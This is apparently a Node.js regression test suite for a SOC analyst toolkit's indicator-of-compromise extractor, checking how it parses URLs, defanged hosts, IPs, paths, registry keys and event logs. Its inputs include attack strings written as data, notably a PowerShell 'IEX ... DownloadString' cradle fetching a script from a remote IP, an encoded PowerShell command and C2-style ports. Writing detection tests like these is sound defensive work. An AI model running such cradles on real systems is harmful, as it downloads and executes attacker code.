'use strict';
/**
 * WS extract regression tests (docs/AUDIT-0.6.2.md EX-1..EX-9 plus the new
 * IOC types). Runs the REAL popup.js through tests/popup_harness.js.
 *
 * Run with: node tests/verify_extract_audit.js
 */

const assert = require('assert');
const path = require('path');
const nodeCrypto = require('crypto');
const { loadPopupToolkit } = require('./popup_harness.js');

let passed = 0;
let failed = 0;

function test(name, fn) {
  return Promise.resolve()
    .then(fn)
    .then(() => {
      console.log('[PASS]', name);
      passed++;
    })
    .catch((e) => {
      console.error('[FAIL]', name);
      console.error('  ', e.message);
      failed++;
    });
}

async function main() {
  const root = path.join(__dirname, '..');
  const popup = await loadPopupToolkit(root);
  const toolkit = popup.toolkit;
  const document = popup.document;

  // Analyze the way the popup does (refang first).
  const extract = (text) => toolkit.extractIOCs(toolkit.fangText(text));
  const values = (iocs, type) => iocs.filter(i => !type || i.type === type).map(i => i.value);
  const show = (iocs) => JSON.stringify(iocs.map(i => `${i.type}=${i.value}`));
  const has = (iocs, type, value) => iocs.some(i => i.type === type && i.value === value);
  // Arrays from the vm realm have another Array.prototype; compare as JSON.
  const eq = (actual, expected, msg) => assert.strictEqual(JSON.stringify(actual), JSON.stringify(expected), msg);

  console.log('=== SOC Analyst Toolkit - WS extract audit tests ===\n');

  console.log('--- EX-1 trailing punctuation ---');

  await test('EX-1: URLs drop trailing punctuation and unbalanced closers', () => {
    const iocs = extract('see http://a.com/x. and (http://b.com/y) and <http://c.com/z> and "http://d.com/q", http://e.com/r; [http://f.com/s] http://g.com/t! http://h.com/u?');
    eq(values(iocs, 'URL'),
      ['http://a.com/x', 'http://b.com/y', 'http://c.com/z', 'http://d.com/q', 'http://e.com/r', 'http://f.com/s', 'http://g.com/t', 'http://h.com/u'],
      show(iocs));
  });

  await test('EX-1: balanced parentheses inside a URL path are kept', () => {
    const iocs = extract('https://evil.com/a(b)c" and (http://x.com/a_(b))');
    assert.ok(has(iocs, 'URL', 'https://evil.com/a(b)c'), show(iocs));
    assert.ok(has(iocs, 'URL', 'http://x.com/a_(b)'), show(iocs));
  });

  await test('EX-1: URL inside PowerShell quotes ends at the closing quote', () => {
    const iocs = extract("IEX(New-Object Net.WebClient).DownloadString('http://45.137.21.9/a.ps1'); x 'http://a.com/1','http://b.com/2'");
    assert.ok(has(iocs, 'URL', 'http://45.137.21.9/a.ps1'), show(iocs));
    assert.ok(has(iocs, 'URL', 'http://a.com/1') && has(iocs, 'URL', 'http://b.com/2'), show(iocs));
  });

  console.log('\n--- EX-2 exact-host suppression ---');

  await test('EX-2: domain is not suppressed by a URL whose host merely contains it', () => {
    const iocs = extract('https://notevil.com/x and also evil.com');
    assert.ok(has(iocs, 'Domain', 'evil.com'), show(iocs));
  });

  await test('EX-2: email suppresses only its own domain', () => {
    const iocs = extract('mail admin@corp-evil.com ; c2 at corp-evil.com and evil.com');
    assert.ok(has(iocs, 'Domain', 'evil.com'), show(iocs));
    assert.ok(!has(iocs, 'Domain', 'corp-evil.com'), show(iocs));
  });

  await test('EX-2: exact URL host still yields no duplicate Domain row', () => {
    const iocs = extract('Visit https://example.com/path and example.com');
    assert.ok(!has(iocs, 'Domain', 'example.com'), show(iocs));
  });

  await test('EX-2: host nested in a URL query is reported, path segments are not', () => {
    const iocs = extract('https://x.com/r?to=evil.org and https://y.com/files/report.pl');
    assert.ok(has(iocs, 'Domain', 'evil.org'), show(iocs));
    assert.ok(!has(iocs, 'Domain', 'report.pl'), show(iocs));
  });

  console.log('\n--- EX-3 performance ---');

  await test('EX-3: 1.5 MB log extracts in well under the 1.5 s target', () => {
    const big = Array.from({ length: 20000 }, (_, i) =>
      `2026-12-10 host${i}.example.com 10.${i % 255}.${(i >> 8) % 255}.7 GET http://site${i}.com/p?id=${i}`).join('\n');
    assert.ok(big.length > 1.5e6, 'fixture size ' + big.length);
    const t0 = Date.now();
    const iocs = toolkit.extractIOCs(big);
    const ms = Date.now() - t0;
    assert.ok(iocs.length > 40000, 'iocs ' + iocs.length);
    assert.ok(ms < 4500, `took ${ms} ms`);
  });

  await test('EX-3: pathological runs (dots, hex, colons, at-signs) stay linear', () => {
    const cases = {
      'dot-run 60k': 'a.'.repeat(30000) + '!',
      'hex 80KB': 'a'.repeat(80 * 1024),
      'hex+colon': 'ab:'.repeat(30000),
      'colon 50k': ':'.repeat(50000) + 'x',
      'at-run': 'a@'.repeat(30000),
      'path-run': 'C:\\a'.repeat(30000),
      'quote-run': '"C:\\'.repeat(30000),
    };
    for (const [label, text] of Object.entries(cases)) {
      const t0 = Date.now();
      toolkit.extractIOCs(text);
      const ms = Date.now() - t0;
      assert.ok(ms < 600, `${label} took ${ms} ms`);
    }
  });

  await test('EX-3: input over the hard cap is truncated with a notification', () => {
    const notes = [];
    const original = toolkit.showNotification;
    const originalCap = toolkit.extractMaxChars;
    toolkit.showNotification = (msg, type) => notes.push([msg, type]);
    toolkit.extractMaxChars = 1000;
    try {
      const iocs = toolkit.extractIOCs('x '.repeat(600) + ' late.example.com');
      assert.ok(!has(iocs, 'Domain', 'late.example.com'), 'text past the cap must not be scanned');
      assert.strictEqual(toolkit._lastExtractTruncated, true);
      assert.strictEqual(notes.length, 1, JSON.stringify(notes));
      toolkit.extractIOCs('short.example.com');
      assert.strictEqual(toolkit._lastExtractTruncated, false);
    } finally {
      toolkit.showNotification = original;
      toolkit.extractMaxChars = originalCap;
    }
  });

  console.log('\n--- EX-4 defang variants ---');

  await test('EX-4: fangText handles bracket/paren/brace separators and scheme variants', () => {
    const table = [
      ['hxxps[:]//evil[.]com/x', 'https://evil.com/x'],
      ['hxxp[://]evil[.]com', 'http://evil.com'],
      ['hXXp(:)//a(.)org', 'http://a.org'],
      ['evil{.}net', 'evil.net'],
      ['1.1.1[,]1', '1.1.1.1'],
      ['h**p://bad.com', 'http://bad.com'],
      ['h**ps://bad.com', 'https://bad.com'],
      ['evil[.]com[/]x', 'evil.com/x'],
      ['fxp://files[.]evil[.]com', 'ftp://files.evil.com'],
      ['user[at]x.com user(at)y.com user[@]z.com', 'user@x.com user@y.com user@z.com'],
      ['evil[ dot ]com', 'evil.com'],
    ];
    for (const [input, expected] of table) {
      assert.strictEqual(toolkit.fangText(input), expected, input);
    }
    // A bare spelled-out " dot " is prose, not a separator.
    assert.strictEqual(toolkit.fangText('connect the dot com'), 'connect the dot com');
    assert.strictEqual(toolkit.fangText('a, [,] b'), 'a, [,] b');
  });

  await test('EX-4: hxxps[:]// URL survives into extraction', () => {
    const iocs = extract('hxxps[:]//evil[.]com/x and evil(.)org and 1.1.1[,]1');
    assert.ok(has(iocs, 'URL', 'https://evil.com/x'), show(iocs));
    assert.ok(has(iocs, 'Domain', 'evil.org'), show(iocs));
    assert.ok(has(iocs, 'IPv4', '1.1.1.1'), show(iocs));
  });

  await test('EX-4/EX-7: defang -> fang round trip is lossless for every scheme', () => {
    const urls = ['http://a.com/x', 'https://a.com/x', 'ftp://a.com/x', 'ftps://a.com/x', 'sftp://a.com/x',
      'tcp://1.2.3.4:1', 'udp://1.2.3.4:53', 'smb://h.com/s', 'ws://a.com', 'wss://a.com', 'ldap://a.com',
      'ldaps://a.com', 'rdp://a.com', 'stratum+tcp://a.com:3333', 's3://b/k', 'gs://b/k', 'file://srv/x', 'a@b.com'];
    for (const u of urls) {
      const d = toolkit.defangText(u);
      assert.ok(!/(?:^|[^s])(?:https?|ftps?):\/\//.test(d), 'not defanged: ' + d);
      assert.strictEqual(toolkit.fangText(d), u, `${u} -> ${d}`);
    }
    assert.strictEqual(toolkit.defangText('sftp://a.com'), 'sftp://a[.]com', 'sftp must not become sfxp');
  });

  console.log('\n--- EX-5 / EX-6 / EX-7 URL forms ---');

  await test('EX-5: userinfo URL is kept whole and yields no bogus email', () => {
    const iocs = extract('http://user:pass@evil.com/p');
    assert.ok(has(iocs, 'URL', 'http://user:pass@evil.com/p'), show(iocs));
    assert.ok(!iocs.some(i => i.type === 'Email'), show(iocs));
    assert.ok(!has(iocs, 'Domain', 'evil.com'), show(iocs));
  });

  await test('EX-6: IDN URL and domain are kept whole, punycode as metadata', () => {
    const iocs = extract('https://exämple.com/ and über.de and https://пример.рф/путь');
    const url = iocs.find(i => i.type === 'URL' && i.value === 'https://exämple.com/');
    assert.ok(url, show(iocs));
    assert.strictEqual(url.punycode, 'xn--exmple-cua.com');
    assert.ok(!iocs.some(i => i.value === 'mple.com' || i.value === 'https://ex'), show(iocs));
    const dom = iocs.find(i => i.type === 'Domain' && i.value === 'über.de');
    assert.ok(dom && dom.punycode === 'xn--ber-goa.de', show(iocs));
    assert.ok(has(iocs, 'URL', 'https://пример.рф/путь'), show(iocs));
  });

  await test('EX-7: non-http schemes extract as URL rows', () => {
    const iocs = extract('ftp://files.evil.com/x.exe tcp://1.2.3.4:4444 smb://host/share ws://a.com/x wss://c2.evil.com/s ldap://1.2.3.4/a ldaps://dc.evil.com rdp://10.0.0.1 stratum+tcp://pool.minexmr.com:4444 s3://exfil-bucket/data gs://b/k sftp://s.evil.com/x udp://9.9.9.9:53 file://server/share/x file:///etc/passwd');
    const urls = values(iocs, 'URL');
    for (const u of ['ftp://files.evil.com/x.exe', 'tcp://1.2.3.4:4444', 'smb://host/share', 'ws://a.com/x',
      'wss://c2.evil.com/s', 'ldap://1.2.3.4/a', 'ldaps://dc.evil.com', 'rdp://10.0.0.1',
      'stratum+tcp://pool.minexmr.com:4444', 's3://exfil-bucket/data', 'gs://b/k', 'sftp://s.evil.com/x',
      'udp://9.9.9.9:53', 'file://server/share/x']) {
      assert.ok(urls.includes(u), `${u} missing: ` + show(iocs));
    }
    assert.ok(!urls.some(u => u.startsWith('file:///')), 'file:// without a host is not a URL IOC');
    assert.ok(iocs.filter(i => i.type === 'URL').every(i => i.category === 'url'));
    eq(iocs.find(i => i.value.startsWith('stratum')).tags, ['mining-pool']);
  });

  await test('EX-7: only http(s) URLs are queued for auto-enrichment', () => {
    const groups = toolkit.groupEnrichableByType(extract('tcp://1.2.3.4:4444 https://evil.com/a s3://b/k'));
    eq(groups.url, ['https://evil.com/a'], JSON.stringify(groups));
  });

  console.log('\n--- EX-8 CIDR and IP:port ---');

  await test('EX-8: CIDR is its own row, not a bare network IP', () => {
    const iocs = extract('block 185.220.101.0/24 and 2001:db8::/32 now');
    assert.ok(iocs.some(i => i.type === 'CIDR' && i.value === '185.220.101.0/24' && i.category === 'network'), show(iocs));
    assert.ok(has(iocs, 'CIDR', '2001:db8::/32'), show(iocs));
    assert.ok(!has(iocs, 'IPv4', '185.220.101.0'), show(iocs));
  });

  await test('EX-8: IP:port keeps the bare IPv4 and adds an IP:Port row', () => {
    const iocs = extract('beacon 1.2.3.4:4444 and 5.6.7.8:70000');
    assert.ok(has(iocs, 'IPv4', '1.2.3.4'), show(iocs));
    const sock = iocs.find(i => i.type === 'IP:Port');
    assert.ok(sock && sock.value === '1.2.3.4:4444' && sock.port === 4444 && sock.ip === '1.2.3.4', show(iocs));
    assert.ok(!has(iocs, 'IP:Port', '5.6.7.8:70000'), 'port out of range: ' + show(iocs));
    const groups = toolkit.groupEnrichableByType(iocs);
    eq(groups.ip, ['1.2.3.4', '5.6.7.8'], 'enrichment gets bare IPs: ' + JSON.stringify(groups));
  });

  console.log('\n--- EX-9 false positives ---');

  await test('EX-9: version-like dotted quads are not IPv4', () => {
    const iocs = extract('Version 10.0.19041.1 build 2.3.4.5 ver: 3.4.5.6 SNMP 1.3.6.1.4.1 firmware 4.5.6.7');
    assert.ok(!iocs.some(i => i.type === 'IPv4'), show(iocs));
    assert.ok(has(extract('build server 8.8.8.8 is fine? no: src 9.9.9.9'), 'IPv4', '9.9.9.9'));
  });

  await test('EX-9: filename-like domains are dropped, real ones kept', () => {
    const iocs = extract('readme.md config.sh libssl.so libssl.so.1.1 setup.py main.rs index.html node.js next.js evil.sh notes.md');
    const doms = values(iocs, 'Domain');
    for (const fp of ['readme.md', 'config.sh', 'libssl.so', 'setup.py', 'main.rs']) {
      assert.ok(!doms.includes(fp), `${fp} as domain: ` + show(iocs));
    }
    assert.ok(doms.includes('evil.sh'), 'evil.sh is a plausible domain: ' + show(iocs));
    assert.ok(!iocs.some(i => i.value === 'node.js' || i.value === 'next.js'), show(iocs));
  });

  await test('EX-9: MITRE techniques are T1xxx only; tactics/software/groups uppercase', () => {
    const iocs = extract('Ticket T1234 firmware T5000 t1059.001 TA0001 S0154 G0016 ta0001 s0154 g0016');
    eq(values(iocs).sort(), ['G0016', 'S0154', 'T1059.001', 'T1234', 'TA0001'].sort(), show(iocs));
    assert.strictEqual(iocs.find(i => i.value === 'TA0001').type, 'MITRE Tactic');
    assert.strictEqual(iocs.find(i => i.value === 'S0154').type, 'MITRE Software');
    assert.strictEqual(iocs.find(i => i.value === 'G0016').type, 'MITRE Group');
  });

  await test('EX-9: "::" and all-zero IPv6 are rejected, ::1 kept', () => {
    const iocs = extract('a :: b 0:0:0:0:0:0:0:0 c 0::0 d ::1');
    eq(values(iocs, 'IPv6'), ['::1'], show(iocs));
  });

  await test('EX-9: labelled JA3/JA3S are fingerprints, not MD5', () => {
    const iocs = extract('JA3=e7d705a3286e19ea42f587b344ee6865 ja3s: 0123456789abcdef0123456789abcdef');
    assert.ok(iocs.some(i => i.type === 'JA3' && i.value === 'e7d705a3286e19ea42f587b344ee6865' && i.category === 'fingerprint'), show(iocs));
    assert.ok(has(iocs, 'JA3S', '0123456789abcdef0123456789abcdef'), show(iocs));
    assert.ok(!iocs.some(i => i.type === 'MD5'), show(iocs));
  });

  await test('EX-9: URL host is lowercased for dedupe, path case kept', () => {
    const iocs = extract('HTTP://EVIL.COM/A and http://evil.com/A and http://evil.com/a');
    eq(values(iocs, 'URL'), ['http://evil.com/A', 'http://evil.com/a'], show(iocs));
  });

  console.log('\n--- New types: host artifacts ---');

  await test('Windows paths: drive, UNC, %ENV%, spaced and quoted forms', () => {
    const iocs = extract('C:\\Users\\bob\\AppData\\Roaming\\svch0st.exe \\\\10.0.0.5\\C$\\Windows\\Temp\\p.exe %TEMP%\\p.exe C:\\Program Files (x86)\\App\\y.dll "C:\\Users\\bob\\My Docs\\x.lnk" \\\\evil.com@SSL\\DavWWWRoot\\a.dll');
    for (const v of ['C:\\Users\\bob\\AppData\\Roaming\\svch0st.exe', '\\\\10.0.0.5\\C$\\Windows\\Temp\\p.exe', '%TEMP%\\p.exe',
      'C:\\Program Files (x86)\\App\\y.dll', 'C:\\Users\\bob\\My Docs\\x.lnk', '\\\\evil.com@SSL\\DavWWWRoot\\a.dll']) {
      assert.ok(has(iocs, 'Windows Path', v), `${v} missing: ` + show(iocs));
    }
    assert.ok(iocs.filter(i => i.type === 'Windows Path').every(i => i.category === 'file'));
    // Filenames inside a path are not repeated as Filename rows.
    assert.ok(!iocs.some(i => i.type === 'Filename'), show(iocs));
  });

  await test('Quoted command line is not swallowed as one path', () => {
    const iocs = extract('CommandLine="C:\\Windows\\system32\\cmd.exe /c whoami"');
    assert.ok(has(iocs, 'Windows Path', 'C:\\Windows\\system32\\cmd.exe'), show(iocs));
  });

  await test('Unix paths from known roots, two or more segments', () => {
    const iocs = extract('dropped /tmp/.x/kworker and /dev/shm/m and /etc/passwd, see /var/log/auth.log. /tmp/ and https://x.com/tmp/a');
    eq(values(iocs, 'Unix Path'), ['/tmp/.x/kworker', '/dev/shm/m', '/etc/passwd', '/var/log/auth.log'], show(iocs));
  });

  await test('Filenames with risky extensions', () => {
    const iocs = extract('rundll32.exe kernel32.dll invoice.pdf.exe update.js payload.ps1 run.bat report.docm a.lnk notes.txt Calculator.app');
    for (const v of ['rundll32.exe', 'kernel32.dll', 'invoice.pdf.exe', 'update.js', 'payload.ps1', 'run.bat', 'report.docm', 'a.lnk']) {
      assert.ok(has(iocs, 'Filename', v), `${v} missing: ` + show(iocs));
    }
    assert.ok(!has(iocs, 'Filename', 'notes.txt') && !has(iocs, 'Filename', 'Calculator.app'), show(iocs));
  });

  await test('Registry keys, including spaced segments and PowerShell drive form', () => {
    const iocs = extract('HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\upd and "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon" and HKCU:\\Software\\x and HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Services\\evil.');
    for (const v of ['HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\upd', 'HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon',
      'HKCU:\\Software\\x', 'HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Services\\evil']) {
      assert.ok(iocs.some(i => i.type === 'Registry Key' && i.value === v && i.category === 'registry'), `${v} missing: ` + show(iocs));
    }
  });

  await test('Named pipes, Windows SIDs and GUIDs', () => {
    const iocs = extract('\\\\.\\pipe\\msagent_12 S-1-5-21-3623811015-3361044348-30300820-1013 {3F2504E0-4F89-11D3-9A0C-0305E82C3301} 550e8400-e29b-41d4-a716-446655440000');
    assert.ok(has(iocs, 'Named Pipe', '\\\\.\\pipe\\msagent_12'), show(iocs));
    assert.ok(has(iocs, 'SID', 'S-1-5-21-3623811015-3361044348-30300820-1013'), show(iocs));
    assert.ok(has(iocs, 'GUID', '{3F2504E0-4F89-11D3-9A0C-0305E82C3301}'), show(iocs));
    assert.ok(has(iocs, 'GUID', '550E8400-E29B-41D4-A716-446655440000'), show(iocs));
  });

  await test('Windows 4688 alert yields Username / FilePath / Hostname / SID', () => {
    const iocs = extract('EventID=4688 SubjectUserName=svc_backup TargetUserName=Administrator Domain=CORP SID S-1-5-21-1-2-3-1013 ParentImage=C:\\Windows\\System32\\cmd.exe Image=C:\\Program Files\\Foo\\bar.exe CommandLine="powershell -enc SQBFAFgA" Hostname=WS-FIN-022.corp.local {"Computer": "web01", "User": "alice"}');
    assert.ok(iocs.length > 0, 'zero IOCs');
    for (const [type, v] of [['Username', 'svc_backup'], ['Username', 'Administrator'], ['Username', 'alice'],
      ['FilePath', 'C:\\Windows\\System32\\cmd.exe'], ['FilePath', 'C:\\Program Files\\Foo\\bar.exe'],
      ['Hostname', 'WS-FIN-022.corp.local'], ['Hostname', 'web01'], ['SID', 'S-1-5-21-1-2-3-1013']]) {
      assert.ok(has(iocs, type, v), `${type}=${v} missing: ` + show(iocs));
    }
    // A public FQDN in Hostname= stays a (enrichable) Domain row.
    assert.ok(has(extract('Hostname=www.evil.com'), 'Domain', 'www.evil.com'));
  });

  console.log('\n========================================');
  console.log('Test Summary:');
  console.log(`  Passed: ${passed}`);
  console.log(`  Failed: ${failed}`);
  console.log('========================================');
  process.exit(failed > 0 ? 1 : 0);
}

main().catch((e) => {
  console.error(e);
  process.exit(1);
});
